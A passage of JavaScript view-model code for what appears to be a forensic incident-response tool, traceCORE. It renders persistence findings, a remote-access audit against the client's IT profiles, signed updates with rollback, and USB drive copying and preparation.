      peHasCur: !!peCur, peName: peCur ? peCur.name : '', peChip: peCur ? peChipF(peCur.status) : '', peStatus: peCur ? (PE_STATUS[peCur.status] || PE_STATUS.unknown)[0] + (peCur.status === 'yours' && peCur.profile ? ' · ' + peCur.profile : '') : '',
      peHasWhy: !!peCur && peCur.why.length > 0, peWhy: peCur ? peCur.why.map(function (t) { return { t: t }; }) : [],
      peFacts: peCur ? [['Runs', peCur.cmd], ['Signed by', peCur.signer], ['Where it is set', peCur.where], ['First seen', peCur.when ? peFmt(peCur.when) + ' (' + peCur.basis + ')' : 'Not known'], ['File SHA-256', peCur.sha]].map(function (f) { return { k: f[0], v: f[1] }; }) : [],
      peRecTitle: peR ? peR[0] : 'No raw record for this item', peRecRows: peR ? peR[1].map(function (r) { return { k: r[0], v: r[1], style: /Data|Action|Decoded|Key|SHA|ID|Value/.test(r[0]) ? 'font-family: ui-monospace, Consolas, monospace; font-size: 12px;' : '' }; }) : [],
      peMakeFinding: function () { if (peCur) { self.peMakeFinding(peCur); } },
      cmPersist: function () { self.peOpen(cmM, cmK); }
    };
    // ===== remote access audit (prototype: RA_SAMPLE; the app supplies the real one through raModel())
    var RAX = self.raModel ? self.raModel() : RA_SAMPLE;
    var raCur = RAX.tools.filter(function (t) { return t.id === s.raSel; })[0] || RAX.tools[0] || null;
    var tms = function (iso) { return Date.parse(iso + (iso.length === 16 ? ':00' : '')); };
    var raW0 = tms(RAX.window[0]), raW1 = tms(RAX.window[1]), raA0 = tms(RAX.axis[0]), raA1 = tms(RAX.axis[1]);
    var pct = function (t) { return Math.max(0, Math.min(100, (t - raA0) / (raA1 - raA0) * 100)); };
    var raFmt = function (iso) { var d = new Date(tms(iso)); var h = d.getHours(); return d.getDate() + ' ' + ['Jan', 'Feb', 'Mar', 'Apr', 'May', 'Jun', 'Jul', 'Aug', 'Sep', 'Oct', 'Nov', 'Dec'][d.getMonth()] + ' ' + (h % 12 || 12) + ':' + String(d.getMinutes()).padStart(2, '0') + ' ' + (h < 12 ? 'AM' : 'PM'); };
    var inWin = function (sess) { var t = tms(sess[0]); return t >= raW0 && t <= raW1; };
    var raChip = function (v) { var c = RA_VERDICT[v] || RA_VERDICT.unknown; return 'font-size: 11px; font-weight: 700; padding: 2px 8px; border-radius: 999px; color: ' + c[1] + '; background: ' + c[2] + ';'; };
    var raBad = RAX.tools.filter(function (t) { return t.verdict === 'not-yours' || t.verdict === 'unknown' || t.verdict === 'never'; });
    var raRecId = s.raRec || (raCur ? ((raCur.sessions[0] || [])[4] || (raCur.sources[0] || [])[3] || '') : '');
    var raR = RA_RECS[raRecId] || (RAX.recs ? RAX.recs[raRecId] : null);
    var raVals = {
      isRemote: s.screen === 'remote', raCaseName: RAX.caseName, raScope: RAX.scope, raProfiles: RAX.profiles, raBack: function () { self.go('cases'); },
      raGroups: ['Remote tools', 'Built into Windows'].map(function (g) { return { title: g.toUpperCase(), items: RAX.tools.filter(function (t) { return t.group === g; }).map(function (t) { var on = raCur && t.id === raCur.id; var n = t.sessions.filter(inWin).length;
        return { name: t.name, verdict: (RA_VERDICT[t.verdict] || RA_VERDICT.unknown)[0] + (t.verdict === 'yours' && t.profile ? ' · ' + t.profile.split(' – ')[0] : ''), chip: raChip(t.verdict), sub: t.state, inWin: t.sessions.length ? n + ' of ' + t.sessions.length + ' sessions in the incident window' : (t.verdict === 'none' ? 'No sessions' : 'No sessions recorded'), inWinColor: n ? '#a11b12' : '#636366',
          open: function () { self.setState({ raSel: t.id, raRec: '' }); }, style: 'width: 100%; display: flex; flex-direction: column; gap: 4px; padding: 12px 16px; border: 0; border-bottom: 1px solid #f0f0f3; text-align: left; ' + (on ? 'background: #e8f1fc; box-shadow: inset 3px 0 0 #0a6cdb;' : 'background: #ffffff;') }; }) }; }),
      raBanner: RAX.noRun ? { text: RAX.scope, icon: 'M12 8v5M12 16v.01', style: 'flex: none; display: flex; gap: 10px; align-items: flex-start; padding: 12px 16px; border-radius: 14px; background: #e5e5ea; color: #3c3c43; font-size: 14px; line-height: 20px;' } : raBad.length ? { text: raBad.length + ' remote tool' + (raBad.length === 1 ? ' that is' : 's that are') + ' not your IT ' + (raBad.length === 1 ? 'was' : 'were') + ' found: ' + raBad.map(function (t) { var n = t.sessions.filter(inWin).length; var lab = (RA_VERDICT[t.verdict] || RA_VERDICT.unknown)[0]; return t.name + ' (' + lab.charAt(0).toLowerCase() + lab.slice(1) + (n ? ', ' + n + ' session' + (n === 1 ? '' : 's') + ' in the window' : ', ' + t.state.charAt(0).toLowerCase() + t.state.slice(1)) + ')'; }).join('; ') + '.', icon: 'M12 9v4M12 17v.01M10.3 3.9L1.8 18a2 2 0 0 0 1.7 3h17a2 2 0 0 0 1.7-3L13.7 3.9a2 2 0 0 0-3.4 0z', style: 'flex: none; display: flex; gap: 10px; align-items: flex-start; padding: 12px 16px; border-radius: 14px; background: #fdecea; color: #7a140c; font-size: 14px; line-height: 20px;' }
        : { text: 'Only your own IT tools were found.', icon: 'M5 12l4 4 10-10', style: 'flex: none; display: flex; gap: 10px; align-items: flex-start; padding: 12px 16px; border-radius: 14px; background: #e3f6e8; color: #1c6b31; font-size: 14px;' },
      raName: raCur ? raCur.name : '', raVerdictStyle: raCur ? raChip(raCur.verdict) + ' align-self: flex-start; font-size: 12px;' : '',
      raVerdictText: !raCur ? '' : raCur.verdict === 'yours' ? 'Your IT · ' + raCur.profile + ': instance and signer match' : raCur.verdict === 'not-yours' ? 'Same product as your IT, but not your instance' : raCur.verdict === 'never' ? 'Built into Windows: never counted as your IT' : raCur.verdict === 'none' ? 'Not used in the period' : 'Not in this client\'s IT profiles',
      raFacts: raCur ? [['Instance', raCur.instance], ['Signed by', raCur.signer], ['State', raCur.state], ['How it got there', raCur.how]].map(function (f) { return { k: f[0], v: f[1] }; }) : [],
      raWindowStyle: 'position: absolute; top: 0; bottom: 0; left: ' + pct(raW0) + '%; width: ' + (pct(raW1) - pct(raW0)) + '%; background: rgba(161, 27, 18, 0.08); border-left: 2px dashed #a11b12; border-right: 2px dashed #a11b12;',
      raBars: raCur ? raCur.sessions.map(function (x) { var l = pct(tms(x[0])), w = Math.max(0.8, (+x[1] || 3) * 60000 / (raA1 - raA0) * 100); var bad = raCur.verdict !== 'yours';
        return { tip: raFmt(x[0]) + ' · ' + x[1] + ' min · ' + x[2], style: 'position: absolute; top: 14px; height: 26px; left: ' + l + '%; width: ' + w + '%; min-width: 6px; border-radius: 4px; background: ' + (bad ? '#d93025' : '#8e8e93') + ';' }; }) : [],
      raAxisFrom: raFmt(RAX.axis[0]).replace(/ \d+:\d+ [AP]M$/, ''), raAxisTo: raFmt(RAX.axis[1]).replace(/ \d+:\d+ [AP]M$/, ''), raWindowLabel: RAX.windowLabel,
      raSessions: raCur ? raCur.sessions.map(function (x) { var w = inWin(x); var on = raRecId === x[4];
        return { start: raFmt(x[0]), len: x[1] === null || x[1] === undefined || x[1] === '' ? 'unknown' : Math.round(x[1]) + ' min', who: x[2], from: x[3], win: w ? 'In window' : 'Outside', winStyle: 'font-size: 12px; font-weight: 700; color: ' + (w ? '#a11b12' : '#636366') + ';', pick: function () { self.setState({ raRec: x[4] }); },
          style: 'width: 100%; display: grid; grid-template-columns: 120px 58px minmax(0, 1.2fr) minmax(0, 1fr) 76px; gap: 12px; align-items: baseline; padding: 10px 20px; border: 0; border-top: 1px solid #f0f0f3; text-align: left; font-size: 13px; ' + (on ? 'background: #e8f1fc; box-shadow: inset 3px 0 0 #0a6cdb;' : 'background: transparent;') }; }) : [],
      raNoSessions: !!raCur && !raCur.sessions.length, raNoSessionsText: raCur && raCur.verdict === 'unknown' ? 'It ran, but its session log was removed, so who connected is not known. Its running is still evidence.' : 'No sessions recorded.',
      raSources: raCur ? raCur.sources.map(function (x) { var on = x[3] && raRecId === x[3];
        return { src: x[1], what: x[2], dot: 'flex: none; width: 10px; height: 10px; border-radius: 50%; margin-top: 4px; background: ' + (x[0] === 'ok' ? '#34c759' : '#c6c6c8') + ';', pick: function () { if (x[3]) { self.setState({ raRec: x[3] }); } },
          style: 'width: 100%; display: grid; grid-template-columns: 14px 180px minmax(0, 1fr); gap: 10px; align-items: baseline; padding: 10px 20px; border: 0; border-top: 1px solid #f0f0f3; text-align: left; font-size: 13px; line-height: 18px; ' + (on ? 'background: #e8f1fc;' : 'background: transparent;') + (x[3] ? '' : ' color: #636366;') }; }) : [],
      raRecTitle: raR ? raR[0] : 'Pick a session or a source', raRecRows: raR ? raR[1].map(function (r) { return { k: r[0], v: r[1], style: /ImagePath|SHA|HostUrl|Record/.test(r[0]) ? 'font-family: ui-monospace, Consolas, monospace; font-size: 12px;' : (r[0] === 'IT profile check' ? 'font-weight: 600; color: ' + (/does not/.test(r[1]) ? '#a11b12' : '#1c6b31') + ';' : '') }; }) : [],
      raHasRunning: !!(RAX.running && RAX.running.length), raRunningTaken: RAX.runningTaken ? 'Live response ' + raFmt(RAX.runningTaken) : '',
      raRunning: (RAX.running || []).map(function (x) { var c = x.connections || [];
        return { app: x.app + (x.verdict === 'yours' ? ' · your IT' : x.verdict ? '' : ' · more than one copy found; the path shows which one'), proc: (x.path || x.process) + ' · PID ' + x.pid + (x.started ? ' · running since ' + raFmt(x.started) : ''), conn: c.length ? 'Connected to ' + c.join(', ') : 'Running, no open connection',
          connStyle: 'font-family: ui-monospace, Consolas, monospace; font-size: 12px; color: ' + (c.length && x.verdict !== 'yours' ? '#a11b12; font-weight: 700;' : '#3c3c43;') }; }),
      raMakeFinding: function () { if (raCur) { self.raMakeFinding(raCur, inWin); } },
      cmRemote: function () { self.raOpen(cmM, cmK); }
    };
    // ===== updates (prototype: UPDX; the app supplies the real list through updModel())
    var UPDX = self.updModel ? self.updModel() : UPD;
    function uInstalled(u) { return s.uInst[u[0]] || u[3]; }
    function uPending(u) { return uInstalled(u) !== u[4]; }
    function uAutoToday(u) { return u[9] && u[7][0] !== 'No change'; }
    var uPendingList = UPDX.filter(uPending);
    var uSelU = UPDX.filter(function (u) { return u[0] === s.uSel; })[0] || UPDX[0];
    function uStateOf(u) { return uPending(u) ? ['UPDATE', '#e8f1fc', '#0858b3'] : s.uPrev[u[0]] ? ['UPDATED', '#e3f6e8', '#1c6b31'] : uAutoToday(u) ? ['UPDATED TODAY', '#e3f6e8', '#1c6b31'] : ['CURRENT', '#f2f2f7', '#636366']; }
    function uRun(ids, label) {
      self.setState({ uBusy: label, uPct: 0 });
      var steps = ['Downloading', 'Checking the signature', 'Checking fingerprints', 'Testing on the sample case', 'Ready'];
      self.tick('upd', 70, function () { var p = self.state.uPct + 4;
        if (p >= 100) { var inst = copy(self.state.uInst); var prev = copy(self.state.uPrev);
          ids.forEach(function (id) { var u = UPDX.filter(function (x) { return x[0] === id; })[0]; prev[id] = inst[id] || u[3]; inst[id] = u[4]; });
          self.setState({ uBusy: '', uPct: 0, uInst: inst, uPrev: prev, toast: (ids.indexOf('app') >= 0 ? 'Installed and tested. The new traceCORE starts the next time you open it; ' : 'Installed and tested; ') + 'previous versions are kept for rollback and existing cases.' }); return false; }
        self.setState({ uPct: p, uBusy: label + ' · ' + steps[Math.min(4, Math.floor(p / 20))] + '…' }); return true; });
    }
    var DS = s.drvSetup || DRV_SAMPLE, dWin = DS.Os === 'windows', dSep = dWin ? '\\' : '/';
    var dFrom = (s.dcFrom === 'zip' && DS.Zip) ? 'zip' : 'drive', dSrcVer = dFrom === 'zip' ? DS.Zip.Version : DS.Version;
    var dSrcPlats = dFrom === 'zip' ? (DS.Zip.Platforms || []) : (DS.Platforms || []);
    var dPick = s.dcPlats || {}; var dOn = function (id) { return id === 'windows-x64' || dPick[id] !== false; };
    var dTargets = []; (DS.Targets || []).forEach(function (t) { (t.Copy || []).forEach(function (c) { dTargets.push({ t: t, c: c }); }); });
    var dName = function (c) { return (dWin ? c.Mount.replace(/\\$/, '') + '  ' : '') + (c.Label || (c.Mount.split('/').pop()) || 'USB drive'); };
    var dSel = dTargets.filter(function (x) { return x.c.Mount === s.dcMount && !x.c.NotOffered; })[0];
    var dPlan = (dSel && s.dcPlan && s.dcPlan.Mount === dSel.c.Mount) ? s.dcPlan : null;
    var dJob = s.drvJob || null, dProg = (dJob && dJob.prog) || null, dDone = !!(dProg && dProg.Done), dErr = dDone ? (dProg.Error || '') : '';
    var dRes = dProg && dProg.Result;
    var dPrepT = (DS.Targets || []).filter(function (t) { return t.Id === s.dpDisk && !t.PrepareNotOffered; })[0];
    var dKept = (DS.Versions || []).filter(function (v) { return !v.Current; });
    var drvVals = {
      uIsDrvCopy: s.uSel === 'drv:copy', uIsDrvVer: s.uSel === 'drv:ver', uIsDrvPrep: s.uSel === 'drv:prep', dcSep: dSep,
      dcShowForm: !(dJob && dJob.kind === 'copy'), dcShowJob: !!(dJob && dJob.kind === 'copy'), dpShowForm: !(dJob && dJob.kind === 'prepare'), dpShowJob: !!(dJob && dJob.kind === 'prepare'),
      dcFromDriveOn: dFrom === 'drive', dcFromZipOn: dFrom === 'zip', dcFromDriveStyle: seg(dFrom === 'drive'), dcFromZipStyle: seg(dFrom === 'zip'),
      dcFromDriveLabel: 'This drive ' + String.fromCharCode(183) + ' ' + DS.Version + ' ' + DS.Edition,
      dcFromZipLabel: DS.Zip ? 'Release ZIP ' + String.fromCharCode(183) + ' ' + DS.Zip.Version + ' ' + DS.Zip.Edition : 'A downloaded release ZIP' + String.fromCharCode(8230),
      dcZipNote: dFrom === 'zip' ? 'Signed release manifest checked (' + (DS.Zip.KeyId || 'Elemental Enterprise') + '). The ZIP is checked again, file by file, while it is copied. ' : (DS.Zip ? '' : ''),
      dcFromDrive: function () { self.drvFrom('drive'); }, dcFromZip: function () { self.drvChooseZip(); },
      dcNoTargets: !dTargets.length, dcHidden: DS.Hidden, dcRefresh: function () { self.drvLoad(true); },
      dcTargets: dTargets.map(function (x) { var c = x.c, t = x.t, off = !!c.NotOffered, sel = !off && c.Mount === s.dcMount, chip = '', cs = 'grey';
        if (off) { chip = 'NOT OFFERED'; } else if (c.TraceCore) { var k = drvCmp(dSrcVer, c.Version); chip = k > 0 ? 'UPDATE ' + c.Version + ' ' + String.fromCharCode(8594) + ' ' + dSrcVer : (k === 0 ? 'SAME VERSION' : 'NEWER ' + c.Version); cs = k > 0 ? 'blue' : 'grey'; } else if (/^(fat32|vfat|fat|msdos)$/i.test(c.FileSystem)) { chip = 'FAT32'; cs = 'amb'; } else { chip = 'NEW DRIVE'; cs = 'green'; }
        if (!off && c.Pending) { chip = 'INTERRUPTED COPY'; cs = 'amb'; }
        var tail = String(t.Serial || '').replace(/[^A-Za-z0-9]/g, ''); tail = tail.length > 4 ? String.fromCharCode(8230) + tail.slice(-4) : tail;
        var sub = off ? (t.Model + ' ' + String.fromCharCode(183) + ' ' + c.NotOffered) : [t.Size + ' ' + t.Bus, c.FileSystem, c.Free + ' free', tail ? 'serial ' + tail : '', c.TraceCore ? 'traceCORE ' + c.Version + ' ' + c.Edition + (c.Cases ? ' with ' + c.Cases + ' case' + (c.Cases === 1 ? '' : 's') : '') : (c.FsNote ? '' : 'no traceCORE yet')].filter(Boolean).join(' ' + String.fromCharCode(183) + ' ') + (c.FsNote && !off ? '. ' + c.FsNote : '');
        return { title: dName(c), chip: chip, chipStyle: drvChip(off ? 'grey' : cs), sub: sub, off: off, sel: sel, style: drvRow(sel, off), dot: drvDot(sel, off), pick: function () { if (!off) { self.drvPick(c.Mount); } } }; }),
      dcPlats: dSrcPlats.map(function (p) { var always = p.Id === 'windows-x64'; return { name: p.Name, sub: drvSize(p.Bytes) + (always ? ' ' + String.fromCharCode(183) + ' always' : ''), on: dOn(p.Id), always: always, toggle: function () { if (!always) { var m = Object.assign({}, self.state.dcPlats || {}); m[p.Id] = !dOn(p.Id); self.setState({ dcPlats: m }); self.drvReplan(); } } }; }),
      dcHasPlan: !!dPlan,
      dcFacts: dPlan ? [['Space', dPlan.Needed + ' needed ' + String.fromCharCode(183) + ' ' + dPlan.Free + ' free' + (dPlan.Problems.some(function (p) { return /space/.test(p); }) ? '' : ' ' + String.fromCharCode(10003))],
        ['Drive', dPlan.Identity.Model + ' ' + (dSel ? dSel.t.Size : '') + (dPlan.Identity.Serial ? ', serial ' + String.fromCharCode(8230) + String(dPlan.Identity.Serial).slice(-4) : '') + (dPlan.Identity.Label ? ', label ' + dPlan.Identity.Label : '') + ' (checked again just before writing)'],
        ['Left as they are', (dPlan.Kept || []).length ? dPlan.Kept.join(' ' + String.fromCharCode(183) + ' ') : 'Nothing there yet: this becomes a new traceCORE drive'],
        ['Kept for going back', dPlan.KeepVersion ? dPlan.KeepVersion + ' moves to traceCORE' + dSep + 'versions' + dSep + ' on ' + dName(dSel.c).split('  ')[0] : (dPlan.Action === 'repair' ? 'Same version: every file is checked and repaired in place' : 'Nothing to keep')],
        ['Edition', DS.Edition + ' stays ' + DS.Edition + '; editions are never mixed on one drive']].map(function (f) { return { k: f[0], v: f[1] }; }) : [],
      dcWarnings: dPlan ? dPlan.Warnings || [] : [], dcProblems: dPlan ? dPlan.Problems || [] : [],
      dcCopyLabel: dSel ? (dPlan && dPlan.Action === 'repair' ? 'Check and repair ' : 'Copy to ') + dName(dSel.c).split('  ')[0] : 'Copy', dcCopyOff: !(dPlan && dPlan.Ok) || !!s.dcBusy,
      dcCopyStyle: (dPlan && dPlan.Ok && !s.dcBusy) ? 'min-height: 44px; padding: 0 22px; border-radius: 999px; border: 0; background: #0a6cdb; color: #ffffff; font-weight: 600;' : 'min-height: 44px; padding: 0 22px; border-radius: 999px; border: 0; background: #0a6cdb; color: #ffffff; font-weight: 600; opacity: 0.4;', dcCopy: function () { if (dPlan && dPlan.Ok) { self.drvCopy(); } },
      djRunning: !!dJob && !dDone, djOk: dDone && !dErr && !!(dRes && dRes.Ok), djErr: dErr || (dDone && dRes && !dRes.Ok ? 'Copied, but something that must not change did: ' + (dRes.Changed || []).slice(0, 3).join('; ') : ''), djFinished: dDone,
      djText: dProg ? dProg.Text : 'Starting', djPct: dProg ? Math.round(dProg.Pct || 0) : 0,
      djDoneText: dRes ? ((dRes.Name || dName({ Mount: dRes.Mount, Label: (dJob && dJob.label) || '' })) + ' now has traceCORE ' + dRes.Version + ' ' + dRes.Edition + '. Every file matches the release manifest, and nothing in Cases, Reports or settings changed.') : '',
      djSteps: (dProg ? (dProg.Steps || []) : []).map(function (x) { return { name: x.Name, detail: x.Detail, mark: x.Bad ? '!' : String.fromCharCode(10003), dot: 'flex: none; width: 18px; height: 18px; border-radius: 50%; color: #ffffff; font-size: 11px; font-weight: 700; text-align: center; line-height: 18px; background: ' + (x.Bad ? '#c4281c' : '#1d8a2e') + ';' }; }),
      djNote: 'If the drive is pulled out mid-copy, it still starts the version it had; the next copy finishes the job or clears the holding folder. Logged on that drive in Reports' + dSep + '_drive' + dSep + (dJob && dJob.kind === 'prepare' ? 'prepare-log.json and copy-log.json.' : 'copy-log.json.'),
      djStop: function () { self.drvStop(); }, djEject: function () { self.drvEject(); }, djEjectLabel: 'Eject ' + (dRes ? (dRes.Name || (dJob && dJob.label) || 'the drive') : 'the drive'),
      djAgain: function () { self.setState({ drvJob: null, dcPlan: null, dcMount: '', dpDisk: '', dpConfirm: '' }); self.drvLoad(true); }, djAgainLabel: dJob && dJob.kind === 'prepare' ? 'Prepare another drive' : 'Copy to another drive',
      dvRows: (DS.Versions || []).map(function (v) { return { ver: v.Version, kept: v.Current ? 'Running now' : String(v.Kept || '').slice(0, 10), check: v.Check, canGo: !v.Current && v.Ok && !DS.Pending, bad: !v.Current && !v.Ok, go: function () { self.drvGoBack(v.Folder, v.Version); },
        verStyle: 'padding: 9px 10px 9px 0; border-bottom: 1px solid #f0f0f3;' + (v.Current ? ' font-weight: 700;' : '') }; }),
      dvNone: !dKept.length, dvPending: DS.Pending ? 'Going back to ' + DS.Pending.To + ' when traceCORE closes. Close traceCORE to finish; it opens again as ' + DS.Pending.To + '.' : '',
      dvCancel: function () { self.drvCancelBack(); }, dvCanTidy: dKept.length > 1, dvTidyLabel: 'Tidy up: remove ' + (dKept.length - 1) + ' older version' + (dKept.length - 1 === 1 ? '' : 's'), dvTidy: function () { self.drvTidy(dKept.slice(1).map(function (v) { return v.Folder; })); },
      dpNoDisks: !(DS.Targets || []).length,
      dpDisks: (DS.Targets || []).map(function (t) { var off = !!t.PrepareNotOffered, sel = !off && t.Id === s.dpDisk; var tail = String(t.Serial || '').replace(/[^A-Za-z0-9]/g, '');
        var parts = (t.Parts || []); var now = parts.length ? 'now: ' + parts.length + ' partition' + (parts.length === 1 ? '' : 's') + ' (' + parts.map(function (p) { var w = [p.Mount ? (dWin ? p.Mount.replace(/\\$/, '') : '') : (dWin ? 'no letter' : 'not mounted'), p.FileSystem || (p.Mount ? '' : 'unknown format'), p.Label ? '"' + p.Label + '"' : ''].filter(Boolean); return w.join(' '); }).join(', ') + ')' : 'now: empty';
        return { title: t.Model + ' ' + String.fromCharCode(183) + ' ' + t.Size, off: off, sel: sel, style: drvRow(sel, off), dot: drvDot(sel, off), pick: function () { if (!off) { self.setState({ dpDisk: t.Id, dpConfirm: '' }); } },
          sub: off ? t.PrepareNotOffered : [t.Bus + ' removable', tail ? 'serial ' + String.fromCharCode(8230) + tail.slice(-4) : '', now].filter(Boolean).join(' ' + String.fromCharCode(183) + ' ') }; }),
      dpHasSel: !!dPrepT, dpSelName: dPrepT ? dPrepT.Model : '', dpSelParts: dPrepT && (dPrepT.Parts || []).length > 1 ? ', on all ' + dPrepT.Parts.length + ' partitions' : '',
      dpConfirmWant: dPrepT ? dPrepT.Confirm : '', dpConfirm: s.dpConfirm || '', dpOnConfirm: function (e) { self.setState({ dpConfirm: e.target.value }); },
      dpEraseOff: !(dPrepT && String(s.dpConfirm || '').trim().toUpperCase() === dPrepT.Confirm.toUpperCase()),
      dpEraseStyle: 'min-height: 44px; padding: 0 22px; border-radius: 999px; border: 0; background: #0a6cdb; color: #ffffff; font-weight: 600; background: #c4281c;' + ((dPrepT && String(s.dpConfirm || '').trim().toUpperCase() === dPrepT.Confirm.toUpperCase()) ? '' : ' opacity: 0.4;'),
      dpErase: function () { if (dPrepT && String(self.state.dpConfirm || '').trim().toUpperCase() === dPrepT.Confirm.toUpperCase()) { self.drvPrepare(dPrepT.Id, self.state.dpConfirm); } },
      dpOsNote: (DS.Os === 'macos' ? 'You enter your Mac password for diskutil.' : (DS.Os === 'linux' ? 'Your desktop asks for permission (pkexec). Needs mkfs.exfat (exfatprogs) and sfdisk.' : 'Windows asks for administrator approval.')) + ' traceCORE checks the drive\'s identity again just before erasing and stops if anything changed. Logged in Reports' + dSep + '_drive' + dSep + 'prepare-log.json on the new drive.'
    };
    var drvGroup = { title: 'THIS DRIVE', items: [['drv:copy', 'Copy traceCORE to a drive', 'Make or update another traceCORE drive', '', ''], ['drv:ver', 'Earlier versions', dKept.length ? dKept.length + ' kept on this drive ' + String.fromCharCode(183) + ' go back if a release misbehaves' : 'None kept yet', dKept.length ? dKept[0].Version : '', 'grey'], ['drv:prep', 'Prepare a new drive', 'Erase a chosen USB drive and set it up', 'EXPERIMENTAL', 'amb']].map(function (d) { var sel = s.uSel === d[0];
      return { name: d[1], ver: d[2], state: d[3], sel: sel, pick: function () { self.setState({ uSel: d[0] }); if (!self.state.drvSetup) { self.drvLoad(false); } }, pill: d[3] ? 'flex: none; ' + drvChip(d[4]) : 'display: none;',
        style: 'width: 100%; display: flex; align-items: center; gap: 10px; min-height: 54px; padding: 6px 18px; border: 0; border-bottom: 1px solid #f0f0f3; text-align: left; ' + (sel ? 'background: #e8f1fc; box-shadow: inset 3px 0 0 #0a6cdb;' : 'background: transparent;') }; }) };
    var uVals = {
      uFootnote: 'Every download is checked against the signed list of fingerprints before it is used, then tested on the built-in sample case. The previous version stays on the drive for rollback and for cases that used it. Nothing is installed on this computer, and nothing changes while a run is in progress.',
      isUpdates: s.screen === 'upd', uIsGh: s.uSel === 'gh' && internal, uIsPart: !(s.uSel === 'gh' && internal) && String(s.uSel || '').indexOf('drv:') !== 0,
      ghOff: s.ghState === 'off', ghWait: s.ghState === 'wait', ghOn: s.ghState === 'on', ghNotReady: s.ghReady === false,
      ghCode: s.ghCode || 'WDJB-MJHT', ghLogin: s.ghLogin || 'jmorgan895', ghPass: s.ghPass || '', ghOnPass: function (e) { self.setState({ ghPass: e.target.value }); },
      ghPackNote: s.ghPackNote || 'The Elemental IT pack (your instances of ScreenConnect, Microsoft 365 and the rest) is read from the private repo, read only.',
      ghStart: function () { self.ghBegin(); }, ghOpen: function () { self.ghOpenPage(); }, ghCancel: function () { self.ghCancelFlow(); },
      ghDisconnect: function () { self.ghDisconnectDrive(); }, ghPack: function () { self.ghFetchPack(); },
      uSummary: 'Running traceCORE ' + uInstalled(UPDX[0]) + (uPending(UPDX[0]) ? ' · ' + UPDX[0][4] + ' available' : ' · newest') + ' · checked today 10:58 · ' + UPDX.filter(uAutoToday).length + ' definitions updated automatically at start',
      uHasPending: uPendingList.length > 0, uInstallAllLabel: 'Install ' + uPendingList.length + ' update' + (uPendingList.length === 1 ? '' : 's'),
      uInstallAll: function () { if (self.updInstall) { self.updInstall(uPendingList.map(function (u) { return u[0]; })); return; } uRun(uPendingList.map(function (u) { return u[0]; }), 'Installing ' + uPendingList.length + ' updates'); },
      uCheck: function () { if (self.updCheck) { self.updCheck(); return; } self.say('Checked github.com/jmorgan895/tracecore: the signed update list is valid. ' + uPendingList.length + ' updates available.'); },
      uFromFile: function () { if (self.updFromFile) { self.updFromFile(); return; } self.say(OTHER_NOTE + 'a file picker for a signed .tcupdate file, for drives that are never online.'); },
      uBusy: !!s.uBusy, uBusyText: s.uBusy, uPct: s.uPct,
      uGroups: [drvGroup].concat(internal ? [{ title: 'INTERNAL UPDATES', items: [{ name: 'Private repo access', ver: s.ghState === 'on' ? 'Signed in as ' + (s.ghLogin || 'jmorgan895') + ' · read-only' : 'jmorgan895/tracecore-internal', state: s.ghState === 'on' ? 'CONNECTED' : 'SIGN IN', sel: s.uSel === 'gh', pick: function () { self.setState({ uSel: 'gh' }); },
        pill: 'flex: none; font-size: 11px; font-weight: 600; padding: 2px 8px; border-radius: 999px; ' + (s.ghState === 'on' ? 'background: #e3f6e8; color: #1c6b31;' : 'background: #fff4e5; color: #8a5a00;'),
        style: 'width: 100%; display: flex; align-items: center; gap: 10px; min-height: 54px; padding: 6px 18px; border: 0; border-bottom: 1px solid #f0f0f3; text-align: left; ' + (s.uSel === 'gh' ? 'background: #e8f1fc; box-shadow: inset 3px 0 0 #0a6cdb;' : 'background: transparent;') }] }] : []).concat(['APP', 'ENGINES', 'DEFINITIONS'].map(function (g) { return { title: g + (g === 'DEFINITIONS' ? ' · INSTALL AUTOMATICALLY' : ' · ASK BEFORE INSTALLING'), items: UPDX.filter(function (u) { return u[1] === g; }).map(function (u) {
        var st = uStateOf(u); var sel = u[0] === s.uSel;
        return { name: u[2], ver: uPending(u) ? uInstalled(u) + ' → ' + u[4] : uInstalled(u), state: st[0], sel: sel, pick: function () { self.setState({ uSel: u[0] }); },
          pill: 'flex: none; font-size: 11px; font-weight: 600; padding: 2px 8px; border-radius: 999px; background: ' + st[1] + '; color: ' + st[2] + ';',
          style: 'width: 100%; display: flex; align-items: center; gap: 10px; min-height: 54px; padding: 6px 18px; border: 0; border-bottom: 1px solid #f0f0f3; text-align: left; ' + (sel ? 'background: #e8f1fc; box-shadow: inset 3px 0 0 #0a6cdb;' : 'background: transparent;') }; }) }; })),
      udName: uSelU[2], udWhat: uSelU[6], udState: uStateOf(uSelU)[0], udPill: 'font-size: 12px; font-weight: 600; padding: 3px 10px; border-radius: 999px; background: ' + uStateOf(uSelU)[1] + '; color: ' + uStateOf(uSelU)[2] + ';',
      udInstalled: uInstalled(uSelU), udInstalledWhen: uPending(uSelU) ? 'Installed 30 Oct' : (uAutoToday(uSelU) || s.uPrev[uSelU[0]] ? 'Installed today' : 'Installed 19 Nov'), udLatest: uSelU[4], udLatestWhen: 'Released ' + (uPending(uSelU) || uAutoToday(uSelU) ? '25 Nov' : '19 Nov'),
      udFacts: [['Source', uSelU[5]], ['Signature', 'Signed list from Elemental Enterprise · valid'], ['Fingerprint', 'SHA-256 ' + ['4f1c', '9a07', 'b3e2', '0d5f', '7c18', 'e6a9'][uSelU[2].length % 6] + '…' + ['21ab', '8f30', 'c4d7', '5e92', 'a0b1', '3d6c'][uSelU[0].length % 6] + ' · matches'], ['Kept for cases', uSelU[8] || 'No older versions needed']].map(function (f) { return { k: f[0], v: f[1] }; }),
      udNotes: uSelU[7], udCanUpdate: uPending(uSelU) && !s.uBusy, udUpdateLabel: uSelU[0] === 'app' ? 'Install traceCORE ' + uSelU[4] : 'Update to ' + uSelU[4],
      udUpdate: function () { if (self.updInstall) { self.updInstall([uSelU[0]]); return; } uRun([uSelU[0]], 'Installing ' + uSelU[2] + ' ' + uSelU[4]); },
      udCanRollback: !!s.uPrev[uSelU[0]] || uAutoToday(uSelU), udPrev: s.uPrev[uSelU[0]] || (uSelU[8].match(/Previous (\S+)/) || [0, 'previous'])[1],
      udRollback: function () { var inst = copy(self.state.uInst); var prev = copy(self.state.uPrev); var to = prev[uSelU[0]]; if (to) { inst[uSelU[0]] = to; delete prev[uSelU[0]]; } self.setState({ uInst: inst, uPrev: prev, toast: uSelU[2] + ' rolled back. The newer version stays on the drive in case you want it again.' }); }
    };
    var OL_USAGE = { hibp: 'Pwned 1 · 10 requests a minute.', vt: '3 of 500 lookups used.', us: '2 of 1,000 searches used.', mx: '12 of 64 DNS lookups used · blocklists: paid plans only · resets 7 PM Eastern.' };
